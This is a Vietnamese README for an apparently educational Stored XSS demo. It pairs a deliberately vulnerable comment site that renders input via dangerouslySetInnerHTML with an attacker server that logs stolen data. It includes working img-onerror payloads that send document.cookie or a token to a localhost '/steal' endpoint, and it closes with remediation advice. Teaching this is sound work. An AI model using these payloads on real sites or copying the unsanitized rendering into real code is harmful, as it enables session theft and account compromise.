# Demo Stored XSS

## 1. Mục đích

Repo này mô phỏng một kịch bản **Stored XSS** gồm 2 hệ thống:

- `site1-vulnerable`: website nạn nhân, cho phép nhập và hiển thị comment.
- `site2-attacker`: server của attacker, dùng để nhận dữ liệu bị exfiltrate.

Luồng tấn công:

1. Attacker chèn payload JavaScript vào comment.
2. Comment được lưu ở backend của `site1-vulnerable`.
3. Khi comment đó được render lại ở frontend, JavaScript trong payload được thực thi.
4. Payload gửi cookie hoặc token sang `site2-attacker`.

## 2. Cấu trúc source code

### `site1-vulnerable/main.py`

- `GET /comments`: trả danh sách comment đang lưu trong bộ nhớ.
- `POST /comments`: nhận comment mới và lưu thẳng vào `db`.
- Không có bước sanitize, encode output, hay validate nội dung nguy hiểm.

### `site1-vulnerable/frontend/App.jsx`

- Gửi comment từ ô nhập liệu lên API.
- Render nội dung comment bằng `dangerouslySetInnerHTML`.
- Đây là điểm kích hoạt Stored XSS vì HTML/JS từ dữ liệu người dùng được render trực tiếp.

### `site2-attacker/attacker.py`

- Cung cấp endpoint `GET /steal`.
- Nhận `cookie` hoặc `token` từ query string.
- Ghi dữ liệu vào file `site2-attacker/stolen_cookies.txt`.

### `docker-compose.yml`

- Chạy 3 service:
  - API nạn nhân ở cổng `8000`
  - Frontend nạn nhân ở cổng `3001`
  - Server attacker ở cổng `8001`

## 3. Cách chạy demo

Yêu cầu:

- Có Docker và Docker Compose

Khởi động toàn bộ hệ thống:

```bash
docker compose up --build
```

Sau khi chạy:

- Frontend nạn nhân: `http://localhost:3001`
- API nạn nhân: `http://localhost:8000/comments`
- Server attacker: `http://localhost:8001/steal`

## 4. Cách demo Stored XSS

### Cách 1: Demo lấy cookie

Vì ứng dụng hiện tại **không tự tạo cookie đăng nhập**, nên để demo rõ việc đánh cắp cookie, cần tạo cookie giả lập trong trình duyệt:

1. Mở `http://localhost:3001`
2. Mở DevTools của trình duyệt
3. Chạy lệnh:

```js
document.cookie = "sessionid=demo-session-123; path=/";
```

4. Trong ô comment, nhập payload sau:

```html
<img src=x onerror="fetch('http://localhost:8001/steal?cookie=' + encodeURIComponent(document.cookie))">
```

5. Bấm `Gửi`
6. Payload sẽ được lưu ở backend
7. Khi comment được render, trình duyệt sẽ gọi sang server attacker

Kiểm tra dữ liệu bị lấy:

```bash
cat site2-attacker/stolen_cookies.txt
```

Kết quả mong đợi:

```text
[timestamp] COOKIE: sessionid=demo-session-123
```

### Cách 2: Demo lấy token giả lập

Frontend hiện đang gửi request với header:

```text
Authorization: Bearer DEMO-TOKEN-123
```

Token này đang được hard-code trong [App.jsx](/Users/haivo/Documents/DHCONGTHUONG/BMWEB/demo01/site1-vulnerable/frontend/App.jsx#L8). Vì nó nằm trong JavaScript phía client, attacker có thể chèn trực tiếp token giả lập vào payload để minh họa việc rò rỉ thông tin nhạy cảm:

```html
<img src=x onerror="fetch('http://localhost:8001/steal?token=' + encodeURIComponent('Bearer DEMO-TOKEN-123'))">
```

Sau khi bấm `Gửi`, kiểm tra file log:

```bash
cat site2-attacker/stolen_cookies.txt
```

## 5. Cách trình bày khi demo

Một kịch bản demo ngắn gọn:

1. Giới thiệu `site1-vulnerable` là trang bình luận.
2. Chỉ ra backend lưu comment trực tiếp, không lọc nội dung.
3. Chỉ ra frontend render comment bằng `dangerouslySetInnerHTML`.
4. Nhập payload XSS vào ô comment và bấm `Gửi`.
5. Mở file `site2-attacker/stolen_cookies.txt` để chứng minh dữ liệu đã bị gửi sang domain attacker.
6. Kết luận đây là **Stored XSS** vì payload được lưu lại trên server và sẽ ảnh hưởng tới người dùng khác khi nội dung đó được hiển thị.

## 6. Các phát hiện review quan trọng

### 6.1. Lỗ hổng Stored XSS là có thật

- Backend lưu nguyên văn dữ liệu người dùng tại [main.py](/Users/haivo/Documents/DHCONGTHUONG/BMWEB/demo01/site1-vulnerable/main.py#L18)
- Frontend render HTML trực tiếp tại [App.jsx](/Users/haivo/Documents/DHCONGTHUONG/BMWEB/demo01/site1-vulnerable/frontend/App.jsx#L36)

Đây là cặp điều kiện điển hình tạo ra Stored XSS.

### 6.2. Frontend hiện chưa tự tải comment khi mở trang

Trong [App.jsx](/Users/haivo/Documents/DHCONGTHUONG/BMWEB/demo01/site1-vulnerable/frontend/App.jsx#L7), hàm `loadComments()` chỉ được gọi sau khi `POST` thành công. Component không gọi `loadComments()` khi mount, dù đã import `useEffect`.

Hệ quả:

- Khi mở mới `http://localhost:3001`, comment đã lưu sẽ không tự hiện ra.
- Điều này làm demo Stored XSS với "nạn nhân truy cập lại trang" chưa thật sự trọn vẹn.
- Muốn nhìn thấy payload đã lưu, hiện tại cần có một hành động làm `loadComments()` chạy lại, ví dụ gửi thêm comment.

### 6.3. Không có cookie thật để đánh cắp nếu chỉ chạy nguyên trạng

Repo hiện không có cơ chế đăng nhập hay set session cookie ở site nạn nhân. Vì vậy nếu dùng payload `document.cookie` ngay lập tức, kết quả có thể rỗng.

Đó là lý do README này hướng dẫn tạo cookie giả lập trong DevTools trước khi demo.

### 6.4. Có file `App.js` trùng logic nhưng không phải entry chính

`main.jsx` đang import [App.jsx](/Users/haivo/Documents/DHCONGTHUONG/BMWEB/demo01/site1-vulnerable/frontend/App.jsx#L1), không phải `App.js`.

Hệ quả:

- Người đọc source có thể sửa nhầm file.
- Khi trình bày demo, nên giải thích rõ file đang được dùng thực tế là `App.jsx`.

## 7. Gợi ý khắc phục

1. Không dùng `dangerouslySetInnerHTML` với dữ liệu người dùng nếu không có sanitize chặt chẽ.
2. Escape hoặc sanitize HTML trước khi render.
3. Validate input ở backend, không lưu trực tiếp payload HTML/JS nguy hiểm.
4. Dùng cookie `HttpOnly` cho session để giảm nguy cơ bị đọc bởi JavaScript.
5. Bật CSP để hạn chế thực thi script ngoài ý muốn.

## 8. File cần theo dõi khi demo

- Frontend nạn nhân: [App.jsx](/Users/haivo/Documents/DHCONGTHUONG/BMWEB/demo01/site1-vulnerable/frontend/App.jsx)
- Backend nạn nhân: [main.py](/Users/haivo/Documents/DHCONGTHUONG/BMWEB/demo01/site1-vulnerable/main.py)
- Server attacker: [attacker.py](/Users/haivo/Documents/DHCONGTHUONG/BMWEB/demo01/site2-attacker/attacker.py)
- Log dữ liệu bị lấy: [stolen_cookies.txt](/Users/haivo/Documents/DHCONGTHUONG/BMWEB/demo01/site2-attacker/stolen_cookies.txt)
